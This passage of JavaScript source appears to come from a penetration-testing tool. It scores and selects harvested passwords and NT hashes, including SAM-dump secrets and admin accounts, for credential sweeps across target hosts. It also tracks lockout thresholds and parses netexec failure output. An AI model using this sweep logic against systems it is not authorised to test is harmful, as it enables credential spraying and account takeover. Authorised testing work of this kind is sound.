    } else if (hasDegUnrecoveredScan) {
      res = { state: 'unreachable', badge: 'Scan retry needed', tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (hostOpenForCred && hostOpenForCred.length === 0 && _hostHasPortScan(eng, ip, hostOpenForCred)) {
      res = { state: 'unreachable', badge: '0 ports', tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (hasOtherSubnetScanned) {
      res = { state: 'unreachable', badge: 'Pivot needed', tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (isCrossHostStandalone || isUnvalidatedHostOriginNoAd || isScannedNonAdSiblingWin || isStandaloneOriginToAd || isLinuxOriginToWinOrAd || isLocalSamToDc) {
      res = { state: 'unreachable', badge: isLocalSamToDc ? 'Local (other host)' : (isCrossHostStandalone || isStandaloneOriginToAd || isLinuxOriginToWinOrAd ? 'Standalone' : 'No AD surface'), tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (noAuthSurface) {
      res = { state: 'unreachable', badge: 'No auth port', tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (ntlmOnlyNoSurface) {
      res = { state: 'unreachable', badge: 'No NTLM port', tone: 'untested', needsSweep: false, untestedProtocols: [] };
    } else if (needsLocalOnly) {
      res = { state: 'untested-local', badge: 'Try --local-auth', tone: 'untested', needsSweep: true, needsLocalAuth: true, untestedProtocols: untestedProtocols };
    } else {
      res = { state: 'untested', badge: 'Untested', tone: 'untested', needsSweep: true, untestedProtocols: untestedProtocols };
    }
    if (cache) cache[cacheKey] = res;
    return res;
  }

  function _isSkippedSweepAccount(uBare) {
    return !uBare || /\$$/.test(uBare) || /^(?:guest|defaultaccount|krbtgt|wdagutilityaccount|dpapi_machinekey|dpapi_userkey|nl\$km|keepass_master|cloudbase-init)$/i.test(uBare);
  }

  function _isSkippedSweepCred(credObj, uBare) {
    var ub = _normBareUser(uBare || (credObj && credObj.user) || '');
    if (_isSkippedSweepAccount(ub)) return true;
    return !!(credObj && (credObj.vaultUnlockOnly || credObj.secretPurpose === 'vault_unlock' || credObj.secret_purpose === 'vault_unlock'
      || credObj.kind === 'keepass_master' || credObj.method === 'keepass' || credObj.via === 'keepass'
      || credObj.hash_type === 'keepass' || credObj.hash_type === 'archive'));
  }

  function _sweepCredSecKey(c) {
    if (!c || !c.user) return '';
    var uBare = _normBareUser(c.user);
    var pw = String(c.password || '').trim();
    var eff = pw ? _ntHashFromCleartext(pw) : ((OBOL.facts && OBOL.facts.normNtHash) ? OBOL.facts.normNtHash(c.nthash) : String(c.nthash || '').trim().toLowerCase());
    if (eff && eff !== '31d6cfe0d16ae931b73c59d7e0c089c0') return uBare + '|eff:' + eff;
    return uBare + '|' + (pw ? ('pw:' + pw) : ('nt:' + String(c.nthash || '').trim().toLowerCase()));
  }

  function _buildSweepCredIndexes(allCreds) {
    var originHostsBySecKey = {}, samBySecKey = {};
    (allCreds || []).forEach(function (c0) {
      if (!c0 || !c0.user || (!c0.password && !c0.nthash)) return;
      var k = _sweepCredSecKey(c0);
      if (!k) return;
      if (c0.originHost) (originHostsBySecKey[k] = originHostsBySecKey[k] || {})[c0.originHost] = 1;
      if (c0.scope && /^host:/i.test(c0.scope)) (originHostsBySecKey[k] = originHostsBySecKey[k] || {})[c0.scope.slice(5)] = 1;
      if (c0.forHost && /^\d{1,3}(?:\.\d{1,3}){3}$/.test(c0.forHost)) (originHostsBySecKey[k] = originHostsBySecKey[k] || {})[c0.forHost] = 1;
      if (c0.method === 'sam-dump' || c0.via === 'sam' || c0.via === 'windows-old' || c0.via === 'reg-save') samBySecKey[k] = 1;
    });
    return { originHostsBySecKey: originHostsBySecKey, samBySecKey: samBySecKey };
  }

  function _credSweepPriority(c, idx, eng, focusIp, originHostsBySecKey, samBySecKey) {
    if (!c) return -1;
    var uBare = _normBareUser(c.user);
    var score = (idx || 0) * 30;
    if (c.forHost || c.realmHint) score += 100;
    if (c.password || c.nthash) score += 50;
    if (/(?:^|[_.-])adm(?:in)?|adm(?:in)?(?:$|[_.-])/i.test(uBare) && !/^(?:administrator|admin|root)$/i.test(uBare)) score += 180;
    if (c.password || !/^(?:administrator|admin|root)$/i.test(uBare)) score += 20;
    if ((c.password || c.nthash) && /^(?:administrator|admin|root)$/i.test(uBare)) score += 10;
    var activeEng = eng || (OBOL.store && OBOL.store.active && OBOL.store.active()) || null;
    var secK = _sweepCredSecKey(c);
    var isSamHive = !!(c.method === 'sam-dump' || c.via === 'sam' || c.via === 'windows-old' || c.via === 'reg-save' || (samBySecKey && secK && samBySecKey[secK]));
    if (isSamHive) score += 120;
    var tgtIp = String(focusIp || (activeEng && (activeEng.activeTarget || (activeEng.params && activeEng.params.target))) || '').trim();
    if (tgtIp) {
      var matchesOrigin = (c.originHost === tgtIp || c.scope === ('host:' + tgtIp) || (originHostsBySecKey && secK && originHostsBySecKey[secK] && originHostsBySecKey[secK][tgtIp]));
      if (matchesOrigin) score += 450;
      if (c.forHost && _credMatchesForHost(activeEng, tgtIp, c)) score += 250;
    }
    if (c.domain && c.accountType !== 'local' && activeEng && Array.isArray(activeEng.facts)) {
      var cDomLow = String(c.domain || '').trim().toLowerCase().replace(/\.$/, '');
      var cDomShort = cDomLow.split('.')[0];
      var isProvenDomainAdmin = activeEng.facts.some(function (f) {
        if (!f || f.state !== 'supported') return false;
        var fk = String(f.kind || '');
        var isAdmFact = /^(?:access\.(?:admin|system)|credential\.admin)$/.test(fk)
          || (/^(?:credential\.validated|(?:smb|winrm|ldap|rdp|wmi|mssql)\.authenticated)$/.test(fk) && f.value && f.value.admin === true);
        if (!isAdmFact || !f.value) return false;
        if (f.value.accountType === 'local' || f.value.local_auth === true || f.value.localAuth === true) return false;
        var fDomLow = String(f.value.domain || f.value.realm || f.value.authRealm || (/^domain:/i.test(f.scope || '') ? f.scope.slice(7) : '') || '').trim().toLowerCase().replace(/\.$/, '');
        if (cDomLow.indexOf('.') > 0 && fDomLow && fDomLow !== cDomLow && fDomLow !== cDomShort) return false;
        if (cDomLow.indexOf('.') < 0 && fDomLow && fDomLow.indexOf('.') > 0 && fDomLow !== cDomLow) return false;
        if (c.id && f.value.credentialId === c.id) return true;
        var fu = _normBareUser(f.value.user || f.value.username || f.value.principal || '');
        return !!(fu && fu === uBare);
      });
      if (isProvenDomainAdmin) score += 600;
    }
    return score;
  }

  function _makeCredOverride(cred, isLocal, fIp) {
    if (!cred) return null;
    return {
      username: cred.user,
      user: cred.user,
      password: cred.password || '',
      nthash: cred.nthash || '',
      credentialId: cred.id || '',
      forHost: cred.forHost || (isLocal ? (fIp || '') : ''),
      realmHint: cred.realmHint || '',
      accountType: isLocal ? 'local' : (cred.accountType || ''),
      authRealm: isLocal ? '' : (cred.domain || ''),
      auth_realm: isLocal ? '' : (cred.domain || '')
    };
  }

  function resolveActiveOrUntestedCred(eng, params) {
    var p = params || (eng && eng.params) || {};
    var focusIp = String(p.target || (eng && eng.activeTarget) || '').trim();
    var tgts = ((eng && eng.targets) || []).map(function (t) { return t && (t.ip || t.id); }).filter(Boolean);
    if (!tgts.length && focusIp) tgts = [focusIp];
    var curUser = String(p.username || p.user || '').trim();
    var curBare = _normBareUser(curUser);
    var curCredId = String(p.credentialId || '').trim();
    var allCreds = _cachedCredentials(eng);
    var curCredObj = null;
    for (var ci0 = 0; ci0 < allCreds.length; ci0++) {
      if (allCreds[ci0] && (allCreds[ci0].id === curCredId || (Array.isArray(allCreds[ci0].altIds) && allCreds[ci0].altIds.indexOf(curCredId) >= 0))) {
        curCredObj = allCreds[ci0];
        break;
      }
    }
    var focusHostAliases = [];
    if (focusIp) {
      focusHostAliases.push(focusIp.toLowerCase());
      var tObj = ((eng && eng.targets) || []).find(function (t) { return t && (t.ip || t.id) === focusIp; });
      if (tObj && tObj.hostname) {
        var hn = String(tObj.hostname).toLowerCase();
        focusHostAliases.push(hn);
        if (hn.indexOf('.') > 0) focusHostAliases.push(hn.split('.')[0]);
      }
      ((eng && eng.facts) || []).forEach(function (f) {
        if (!f || f.state !== 'supported' || f.scope !== ('host:' + focusIp) || f.kind !== 'host.hostname' || !f.value) return;
        var fhn = String(f.value.hostname || f.value.name || '').toLowerCase();
        if (fhn) {
          focusHostAliases.push(fhn);
          if (fhn.indexOf('.') > 0) focusHostAliases.push(fhn.split('.')[0]);
        }
      });
    }
    var isManualFocusCred = !!(focusIp && curCredId && OBOL.context && typeof OBOL.context.manualSelectedId === 'function' && OBOL.context.manualSelectedId(eng, focusIp) === curCredId);
    if (isManualFocusCred && curCredObj && curBare && !_isSkippedSweepCred(curCredObj, curBare)) {
      var curSt0 = _hostCredStatus(eng, focusIp, curBare, curCredId, curCredObj);
      if (curSt0.needsSweep) {
        return {
          user: curCredObj.user,
          userBare: curBare,
          credId: curCredObj.id || curCredId,
          credObj: curCredObj,
          overrideParams: _makeCredOverride(curCredObj, !!curSt0.needsLocalAuth, focusIp)
        };
      }
    }
    var sweepIdxResolve = _buildSweepCredIndexes(allCreds);
    if (focusIp && allCreds.length > 0) {
      var bestFocus = null, bestFocusBare = '', bestFocusScore = -999999, bestFocusLocal = false;
      for (var cfi = 0; cfi < allCreds.length; cfi++) {
        var cf = allCreds[cfi];
        if (!cf || !cf.user || (!cf.password && !cf.nthash)) continue;
        var cfb = _normBareUser(cf.user);
        if (_isSkippedSweepCred(cf, cfb)) continue;
        var cfSt = _hostCredStatus(eng, focusIp, cfb, cf.id, cf);
        if (cfSt.needsSweep) {
          var fsc = _credSweepPriority(cf, cfi, eng, focusIp, sweepIdxResolve.originHostsBySecKey, sweepIdxResolve.samBySecKey);
          if (cf.forHost && focusHostAliases.indexOf(String(cf.forHost).toLowerCase()) >= 0) fsc += 200;
          if (cfSt.state === 'untested' || cfSt.state === 'untested-local') fsc += 100;
          if (cf.id === curCredId || cfb === curBare) fsc += 25;
          if (fsc > bestFocusScore) {
            bestFocusScore = fsc;
            bestFocus = cf;
            bestFocusBare = cfb;
            bestFocusLocal = !!cfSt.needsLocalAuth;
          }
        }
      }
      if (bestFocus) {
        return {
          user: bestFocus.user,
          userBare: bestFocusBare,
          credId: bestFocus.id || '',
          credObj: bestFocus,
          overrideParams: _makeCredOverride(bestFocus, bestFocusLocal, focusIp)
        };
      }
    }
    if (focusIp && curBare && !_isSkippedSweepCred(curCredObj, curBare)) {
      var curFocusSt = _hostCredStatus(eng, focusIp, curBare, curCredId, curCredObj);
      if (curFocusSt.needsSweep) {
        return {
          user: curUser,
          userBare: curBare,
          credId: curCredId,
          credObj: curCredObj,
          overrideParams: curCredObj
            ? _makeCredOverride(curCredObj, !!curFocusSt.needsLocalAuth, focusIp)
            : (curFocusSt.needsLocalAuth ? {
                username: curUser,
                user: curUser,
                password: p.password || '',
                nthash: p.nthash || '',
                credentialId: curCredId,
                forHost: focusIp,
                accountType: 'local'
              } : null)
        };
      }
    }
    if (curBare && !_isSkippedSweepCred(curCredObj, curBare) && tgts.length >= 1) {
      var curHasUntested = tgts.some(function (ip) {
        return _hostCredStatus(eng, ip, curBare, curCredId, curCredObj).needsSweep;
      });
      if (curHasUntested) {
        var curUntDom = tgts.some(function (ip) {
          var st = _hostCredStatus(eng, ip, curBare, curCredId, curCredObj);
          return st.needsSweep && !st.needsLocalAuth;
        });
        var curUntLocIp = tgts.filter(function (ip) {
          var st = _hostCredStatus(eng, ip, curBare, curCredId, curCredObj);
          return st.needsSweep && st.needsLocalAuth;
        })[0] || '';
        var curUntIsLocal = !!(curCredObj && (curCredObj.accountType === 'local' || (!curUntDom && curUntLocIp)));
        return {
          user: curUser,
          userBare: curBare,
          credId: curCredId,
          credObj: curCredObj,
          overrideParams: curCredObj ? _makeCredOverride(curCredObj, curUntIsLocal, curUntLocIp || focusIp) : null
        };
      }
    }
    if (tgts.length >= 1 && allCreds.length > 0) {
      var best = null, bestBare = '', bestScore = -999999;
      for (var ci = 0; ci < allCreds.length; ci++) {
        var c = allCreds[ci];
        if (!c || !c.user || (!c.password && !c.nthash)) continue;
        var cb = _normBareUser(c.user);
        if (_isSkippedSweepCred(c, cb)) continue;
        var hasUnt = tgts.some(function (ip) {
          return _hostCredStatus(eng, ip, cb, c.id, c).needsSweep;
        });
        if (hasUnt) {
          var sc = _credSweepPriority(c, ci, eng, focusIp, sweepIdxResolve.originHostsBySecKey, sweepIdxResolve.samBySecKey);
          if (sc > bestScore) {
            bestScore = sc;
            best = c;
            bestBare = cb;
          }
        }
      }
      if (best) {
        var bestHasDom = tgts.some(function (ip) {
          var st = _hostCredStatus(eng, ip, bestBare, best.id, best);
          return st.needsSweep && !st.needsLocalAuth;
        });
        var bestLocIp = tgts.filter(function (ip) {
          var st = _hostCredStatus(eng, ip, bestBare, best.id, best);
          return st.needsSweep && st.needsLocalAuth;
        })[0] || '';
        var bestIsLocal = !!(best.accountType === 'local' || (!bestHasDom && bestLocIp));
        return {
          user: best.user,
          userBare: bestBare,
          credId: best.id || '',
          credObj: best,
          overrideParams: _makeCredOverride(best, bestIsLocal, bestLocIp)
        };
      }
    }
    return { user: curUser, userBare: curBare, credId: curCredId, credObj: curCredObj, overrideParams: curCredObj ? _makeCredOverride(curCredObj, curCredObj.accountType === 'local', focusIp) : null };
  }

  function hasUntestedHostForCred(eng, params) {
    if (!eng) return false;
    var p = params || (eng && eng.params) || {};
    var tgts = ((eng && eng.targets) || []).map(function (t) { return t && (t.ip || t.id); }).filter(Boolean);
    if (!tgts.length && p.target) tgts = [String(p.target).trim()];
    if (!tgts.length) return false;
    var resolved = resolveActiveOrUntestedCred(eng, params);
    if (!resolved.userBare || _isSkippedSweepCred(resolved.credObj, resolved.userBare)) return false;
    return tgts.some(function (ip) {
      return ip ? _hostCredStatus(eng, ip, resolved.userBare, resolved.credId, resolved.credObj).needsSweep : false;
    });
  }

  function _hasManualUntestedCredSel(eng, ip) {
    if (!eng || !ip || !OBOL.context || typeof OBOL.context.manualSelectedId !== 'function') return false;
    var mid = OBOL.context.manualSelectedId(eng, ip);
    if (!mid) return false;
    var allC = _cachedCredentials(eng);
    var mc = null;
    for (var i = 0; i < allC.length; i++) {
      if (allC[i] && (allC[i].id === mid || (Array.isArray(allC[i].altIds) && allC[i].altIds.indexOf(mid) >= 0))) { mc = allC[i]; break; }
    }
    if (!mc || !mc.user) return false;
    var ub = _normBareUser(mc.user);
    if (_isSkippedSweepCred(mc, ub)) return false;
    return !!_hostCredStatus(eng, ip, ub, mc.id, mc).needsSweep;
  }

  function _shQuote(s) {
    return "'" + String(s == null ? '' : s).replace(/'/g, "'\\''") + "'";
  }

  function _hostDomainStatus(eng, ip) {
    var facts = (eng && eng.facts) || [];
    var scope = 'host:' + ip;
    var hasAd = false, isDc = false, hasWg = false, hasExplicitWg = false;
    var shortNames = {};
    var tMeta = ((eng && eng.targets) || []).find(function (t) { return t && (t.ip || t.id) === ip; });
    if (tMeta && tMeta.hostname) {
      var thn = String(tMeta.hostname).trim().toLowerCase();
      shortNames[thn] = 1;
      if (thn.indexOf('.') > 0) shortNames[thn.split('.')[0]] = 1;
    }
    for (var hi = 0; hi < facts.length; hi++) {
      var hf = facts[hi];
      if (!hf || hf.state !== 'supported' || hf.scope !== scope || hf.kind !== 'host.hostname' || !hf.value) continue;
      var hn = String(hf.value.hostname || hf.value.name || '').trim().toLowerCase();
      if (hn) { shortNames[hn] = 1; if (hn.indexOf('.') > 0) shortNames[hn.split('.')[0]] = 1; }
    }
    for (var i = 0; i < facts.length; i++) {
      var f = facts[i];
      if (!f || f.state !== 'supported' || f.scope !== scope) continue;
      if (/^(?:ad\.domain_controller|ad\.dc_candidate|kerberos\.reachable|port:88)$/.test(f.kind)) { isDc = true; hasAd = true; }
      if (f.kind === 'ad.domain_known') {
        hasAd = true;
      } else if (f.kind === 'host.domain' && f.value) {
        var dn = String(f.value.domain || f.value.name || '').trim().toLowerCase();
        if (dn.indexOf('.') > 0 && dn !== 'workgroup') hasAd = true;
        else if (dn && (dn === 'workgroup' || shortNames[dn])) hasWg = true;
      }
      if (f.kind === 'host.workgroup' && f.value && (f.value.standalone === true || (f.value.workgroup && String(f.value.workgroup).indexOf('.') < 0))) {
        hasExplicitWg = true;
        hasWg = true;
      }
      if (f.kind === 'smb.signing' && f.value && f.value.workgroup === true) {
        hasWg = true;
      }
    }
    var hasAdByMeta = false, isDcByMeta = false, hasWgByMeta = false;
    if (tMeta && !hasExplicitWg) {
      var tmRole = String(tMeta.role || '').trim().toLowerCase();
      var tmDom = String(tMeta.domain || '').trim().toLowerCase().replace(/\.$/, '');
      if (tmRole === 'dc') { isDcByMeta = true; hasAdByMeta = true; }
      else if (tmRole === 'ad' || (tmDom && tmDom.indexOf('.') > 0 && tmDom !== 'workgroup')) { hasAdByMeta = true; }
      else if (tmRole === 'standalone') { hasWgByMeta = true; }
    }
    var hasAdMeta = hasAd || hasAdByMeta;
    var isDcMeta = isDc || isDcByMeta;
    var isStandaloneMeta = (hasWg || hasWgByMeta) && !hasAdMeta;
    return {
      hasAd: hasAd,
      isDc: isDc,
      isAdMember: hasAd && !isDc,
      isStandaloneWorkgroup: hasWg && !hasAd,
      hasAdMeta: hasAdMeta,
      isDcMeta: isDcMeta,
      isStandaloneMeta: isStandaloneMeta
    };
  }

  function _ntHashFromCleartext(str) {
    return (OBOL.facts && typeof OBOL.facts.ntHashFromCleartext === 'function')
      ? OBOL.facts.ntHashFromCleartext(str)
      : '';
  }

  function computeMassCredSweep(eng, explicitTargetIps, opts) {
    var e = eng || (OBOL.store && OBOL.store.active && OBOL.store.active()) || {};
    opts = opts || {};
    var scopedCredId = opts.scopedCredId || '';
    var tgts = (e.targets || []).filter(function (t) { return t && (t.ip || t.id); });
    if (!tgts.length) return null;
    var unownedIps = (Array.isArray(explicitTargetIps) && explicitTargetIps.length)
      ? explicitTargetIps.slice().filter(function (ip) {
          var st = _hostCredStatus(e, ip, '__probe__', '');
          return st.state !== 'owned' && st.state !== 'admin' && st.state !== 'unreachable';
        })
      : tgts.map(function (t) { return t.ip || t.id; }).filter(function (ip) {
          var st = _hostCredStatus(e, ip, '__probe__', '');
          return st.state !== 'owned' && st.state !== 'admin' && st.state !== 'unreachable';
        });
    if (!unownedIps.length) return null;

    var allCreds = _cachedCredentials(e).slice();
    var sweepIdx = _buildSweepCredIndexes(allCreds);
    var focusIpForSweep = String(opts.focusIp || (e && (e.activeTarget || (e.params && e.params.target))) || (unownedIps.length === 1 ? unownedIps[0] : '') || '').trim();
    var indexedCreds = allCreds.map(function (c, i) {
      return { c: c, idx: i, score: _credSweepPriority(c, i, e, focusIpForSweep, sweepIdx.originHostsBySecKey, sweepIdx.samBySecKey) };
    });
    indexedCreds.sort(function (a, b) { return b.score - a.score; });

    function _normSweepNtHash(rawNt) {
      if (OBOL.facts && typeof OBOL.facts.normNtHash === 'function') return OBOL.facts.normNtHash(rawNt);
      var s = String(rawNt || '').trim().toLowerCase();
      if (/^[0-9a-f]{32}:[0-9a-f]{32}$/.test(s)) s = s.slice(33);
      if (s === '31d6cfe0d16ae931b73c59d7e0c089c0') return '';
      return s;
    }
    function _sweepSecretKey(uBare, pw, nt) {
      var eff = pw ? _ntHashFromCleartext(pw) : _normSweepNtHash(nt);
      if (eff && eff !== '31d6cfe0d16ae931b73c59d7e0c089c0') return uBare + '|eff:' + eff;
      return uBare + '|' + (pw ? ('pw:' + pw) : ('nt:' + nt));
    }

    var knownPwHashesByUser = {};
    var hasLocalHintByUserSecret = {};
    var localTwinByUserSecret = {};
    var hasDomainHintByUserSecret = {};
    var hasNonLocalByUserSecret = {};
    var domainByUserSecret = {};
    var hasUnscopedGlobalByUserSecret = {};
    if (!scopedCredId) {
      indexedCreds.forEach(function (entry0) {
        var c0 = entry0.c;
        if (!c0 || !c0.user) return;
        var ub0 = _normBareUser(c0.user);
        if (_isSkippedSweepCred(c0, ub0)) return;
        var pw0 = String(c0.password || '').trim();
        var nt0 = _normSweepNtHash(c0.nthash);
        if (!pw0 && !nt0) return;
        if (pw0) {
          var derivedNt = _ntHashFromCleartext(pw0);
          if (derivedNt && derivedNt !== '31d6cfe0d16ae931b73c59d7e0c089c0') knownPwHashesByUser[ub0 + '|' + derivedNt] = 1;
        }
        var secKey0 = _sweepSecretKey(ub0, pw0, nt0);
        if (c0.forHost || c0.accountType === 'local') {
          hasLocalHintByUserSecret[secKey0] = 1;
          if (!localTwinByUserSecret[secKey0] || (localTwinByUserSecret[secKey0].accountType !== 'local' && c0.accountType === 'local')) {
            localTwinByUserSecret[secKey0] = c0;
          }
        }
        if (c0.accountType !== 'local' && !c0.forHost) {
          hasNonLocalByUserSecret[secKey0] = 1;
          if (c0.domain) {
            hasDomainHintByUserSecret[secKey0] = 1;
            if (!domainByUserSecret[secKey0]) domainByUserSecret[secKey0] = c0.domain;
          } else if (!c0.originHost && !/^host:/i.test(c0.scope || '')) {
            hasUnscopedGlobalByUserSecret[secKey0] = 1;
          }
        }
      });
    }

    var hasPasswordPolicyFact = false;
    var lockoutThreshold = 0;
    var lockoutObsWindow = 0;
    (e.facts || []).forEach(function (f) {
      if (!f || f.state !== 'supported' || f.kind !== 'ad.password_policy' || !f.value) return;
      hasPasswordPolicyFact = true;
      var rawTh = f.value.lockoutThreshold !== undefined ? f.value.lockoutThreshold
        : (f.value.threshold !== undefined ? f.value.threshold : f.value.lockout_threshold);
      var nTh = parseInt(rawTh, 10);
      if (!isNaN(nTh) && nTh > 0 && (lockoutThreshold === 0 || nTh < lockoutThreshold)) {
        lockoutThreshold = nTh;
        var wMin = parseInt(f.value.lockoutObservationWindow !== undefined ? f.value.lockoutObservationWindow : (f.value.windowMin || 30), 10);
        if (!isNaN(wMin) && wMin > 0) lockoutObsWindow = wMin;
      }
    });

    function _isCredValidatedOnAd(credObj, uBare) {
      if (!uBare) return false;
      var cId = (credObj && credObj.id) || '';
      var cPw = credObj ? String(credObj.password || '').trim() : '';
      var cNt = credObj ? _normSweepNtHash(credObj.nthash) : '';
      return (e.facts || []).some(function (f) {
        if (!f || f.state !== 'supported' || !f.value) return false;
        if (!/^(?:credential\.validated|(?:smb|winrm|ldap|mssql|wmi|rdp|kerberos)\.authenticated)$/.test(f.kind || '')) return false;
        if (f.value.local_auth === true || f.value.localAuth === true || String(f.value.domain || '').trim() === '.') return false;
        var sc = String(f.scope || '');
        var fIp = /^host:/i.test(sc) ? sc.slice(5) : String(f.value.host || f.value.target || '').trim();
        var isAdCtx = /^domain:/i.test(sc)
          || (fIp && _hostDomainStatus(e, fIp).hasAd)
          || (f.value.domain && String(f.value.domain).indexOf('.') > 0 && String(f.value.domain).toLowerCase() !== 'workgroup');
        if (!isAdCtx) return false;
        var fu = _normBareUser(f.value.user || f.value.username || f.value.principal || '');
        var idMatch = !!(cId && f.value.credentialId && f.value.credentialId === cId);
        if (!idMatch && fu !== uBare) return false;
        if (cPw && f.value.password && String(f.value.password).trim() !== cPw) return false;
        if (cNt && f.value.nthash && _normSweepNtHash(f.value.nthash) !== cNt) return false;
        return true;
      });
    }

    function _countFailedDomainAttemptsForCred(uBare) {
      if (!uBare) return 0;
      var blockerCounts = {}, refutedCounts = {}, actCounts = {};
      (e.facts || []).forEach(function (f) {
        if (!f || !f.value) return;
        var isBlocker = (f.state === 'supported' && f.kind === 'blocker.logon_failure');
        var isRefuted = (f.state === 'refuted' && f.kind === 'credential.validation');
        if (!isBlocker && !isRefuted) return;
        if (f.value.local_auth === true || f.value.localAuth === true || String(f.value.domain || '').trim() === '.') return;
        var fu = _normBareUser(f.value.user || f.value.username || f.value.principal || '');
        if (fu !== uBare) return;
        var sc = String(f.scope || '');
        var fIp = /^host:/i.test(sc) ? sc.slice(5) : String(f.value.host || f.value.target || '').trim();
        var isAdCtx = /^domain:/i.test(sc)
          || (fIp && _hostDomainStatus(e, fIp).hasAd)
          || (f.value.domain && String(f.value.domain).indexOf('.') > 0 && String(f.value.domain).toLowerCase() !== 'workgroup');
        if (!isAdCtx) return;
        var svc = String(f.value.service || f.value.protocol || 'smb').toLowerCase();
        var fk = (fIp || 'domain') + '|' + svc;
        if (isBlocker) blockerCounts[fk] = (blockerCounts[fk] || 0) + 1;
        else refutedCounts[fk] = (refutedCounts[fk] || 0) + 1;
      });
      var escU = uBare.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
      var failUserRe = new RegExp('^\\s*(SMB|WINRM(?:-SSL)?|LDAP|LDAPS|RDP|MSSQL|WMI|KERBEROS)\\s+(\\d{1,3}(?:\\.\\d{1,3}){3})\\b[^\\r\\n]*\\[-\\][^\\r\\n]*\\b' + escU + ':', 'gmi');
      (e.activities || []).forEach(function (act) {
        if (!act) return;
        var cmdStr = String(act.command || act.dispatch || '');
        if (/(?:^|\s)--local-auth\b/i.test(cmdStr) && !/\b(?:nxc|netexec|crackmapexec|cme)\b[^;\n]*\b(?!.*--local-auth)/i.test(cmdStr)) return;
        var outStr = String(act.output || act.stdout || '');
        var m;
        failUserRe.lastIndex = 0;
        while ((m = failUserRe.exec(outStr)) !== null) {
          var aSvc = m[1].toLowerCase().replace(/-ssl$/, '');
          var aIp = m[2];
          if (!_hostDomainStatus(e, aIp).hasAd) continue;
          var ak = aIp + '|' + aSvc;
          actCounts[ak] = (actCounts[ak] || 0) + 1;
        }
      });
      var allKeys = {};
      Object.keys(blockerCounts).forEach(function (k) { allKeys[k] = 1; });
      Object.keys(refutedCounts).forEach(function (k) { allKeys[k] = 1; });
      Object.keys(actCounts).forEach(function (k) { allKeys[k] = 1; });
      var total = 0;
      Object.keys(allKeys).forEach(function (k) {
        total += Math.max(blockerCounts[k] || 0, refutedCounts[k] || 0, actCounts[k] || 0);
      });
      return total;
    }

    var seenUserSecret = {};
    var untestedCreds = [];
    var cmdObjs = [];
    var seenCmdStr = {};
    var hasAnyAdInSweep = false;
    var firstAdDomIp = '';
    var suppressedProtocolsCount = 0;
    var lockoutPausedCreds = [];
    function pushSweepCmd(cmdStr, meta) {
      if (!cmdStr || seenCmdStr[cmdStr]) return;
      seenCmdStr[cmdStr] = 1;
      cmdObjs.push(Object.assign({ str: cmdStr, isDomainSmb: false, isValidatedAd: false }, meta || {}));
    }
    indexedCreds.forEach(function (entry) {
      var c = entry.c;
      if (!c || !c.user) return;
      if (scopedCredId && c.id !== scopedCredId && (!Array.isArray(c.altIds) || c.altIds.indexOf(scopedCredId) < 0)) return;
      var uBare = _normBareUser(c.user);
      if (_isSkippedSweepCred(c, uBare)) return;
      var pw = String(c.password || '').trim();
      var nt = _normSweepNtHash(c.nthash);
      if (!pw && !nt) return;
      if (!scopedCredId && !pw && nt && knownPwHashesByUser[uBare + '|' + nt]) return;
      var secKey = _sweepSecretKey(uBare, pw, nt);
      if (!scopedCredId) {
        if (seenUserSecret[secKey]) return;
      }
      var mergedCred = c;
      if (!scopedCredId && hasLocalHintByUserSecret[secKey] && hasNonLocalByUserSecret[secKey]) {
        var mergedPatch = {
          forHost: '',
          accountType: domainByUserSecret[secKey] ? 'domain' : '',
          domain: c.domain || domainByUserSecret[secKey] || '',
          _foreignOrigins: (sweepIdx && sweepIdx.originHostsBySecKey && sweepIdx.originHostsBySecKey[secKey])
            ? Object.keys(sweepIdx.originHostsBySecKey[secKey])
            : (c.originHost ? [c.originHost] : [])
        };
        if (hasUnscopedGlobalByUserSecret[secKey]) {
          mergedPatch.originHost = '';
          mergedPatch.scope = '';
        }
        mergedCred = Object.assign({}, c, mergedPatch);
      }
      var domainPendingIps = [];
      var localOnlyPendingIps = [];
      var localAllowedByIp = {};
      var statusByIp = {};
      var localTwin = !scopedCredId ? localTwinByUserSecret[secKey] : null;
      var pendingForCred = unownedIps.filter(function (ip) {
        var ds0 = _hostDomainStatus(e, ip);
        var st = _hostCredStatus(e, ip, uBare, mergedCred.id, mergedCred);
        var stLoc = (localTwin && !(ds0.isDc || ds0.isDcMeta) && localTwin.id !== mergedCred.id)
          ? _hostCredStatus(e, ip, uBare, localTwin.id, localTwin)
          : null;
        if (st.needsSweep) {
          statusByIp[ip] = st;
          if (st.needsLocalAuth) {
            localOnlyPendingIps.push(ip);
            localAllowedByIp[ip] = true;
          } else {
            domainPendingIps.push(ip);
            localAllowedByIp[ip] = stLoc ? !!stLoc.needsSweep : true;
          }
          return true;
        }
        if (stLoc && stLoc.needsSweep && ds0.isAdMember) {
          statusByIp[ip] = stLoc;
          localOnlyPendingIps.push(ip);
          localAllowedByIp[ip] = true;
          return true;
        }
        return false;
      });
      if (!pendingForCred.length) return;
      if (!scopedCredId) {
        seenUserSecret[secKey] = 1;
      }
      var mergedHasLocalHint = !!(c.forHost || c.accountType === 'local' || hasLocalHintByUserSecret[secKey]);
      var mergedHasDomain = !!(mergedCred.domain || hasDomainHintByUserSecret[secKey]);
      var mergedHasNonLocal = !!(mergedHasDomain || hasNonLocalByUserSecret[secKey] || (!c.forHost && c.accountType !== 'local'));
      untestedCreds.push({
        id: c.id || '',
        user: c.user,
        domain: mergedCred.domain || '',
        forHost: mergedCred.forHost || '',
        realmHint: c.realmHint || '',
        type: pw ? 'PW' : 'NT',
        pendingIps: pendingForCred
      });
      var wantProto = function (ip, proto) {
        var st = statusByIp[ip];
        return !st || !Array.isArray(st.untestedProtocols) || !st.untestedProtocols.length || st.untestedProtocols.indexOf(proto) >= 0;
      };
      var hasSmb = function (ip) {
        var hp = _hostOpenPorts(e, ip);
        return (!hp || !hp.length || hp.indexOf(445) >= 0 || hp.indexOf(139) >= 0) && wantProto(ip, 'smb');
      };
      var hasWmi = function (ip) {
        var hp = _hostOpenPorts(e, ip);
        return hp && hp.indexOf(135) >= 0 && hp.indexOf(445) < 0 && hp.indexOf(139) < 0 && wantProto(ip, 'wmi');
      };
      var hasWinrm = function (ip) {
        var hp = _hostOpenPorts(e, ip);
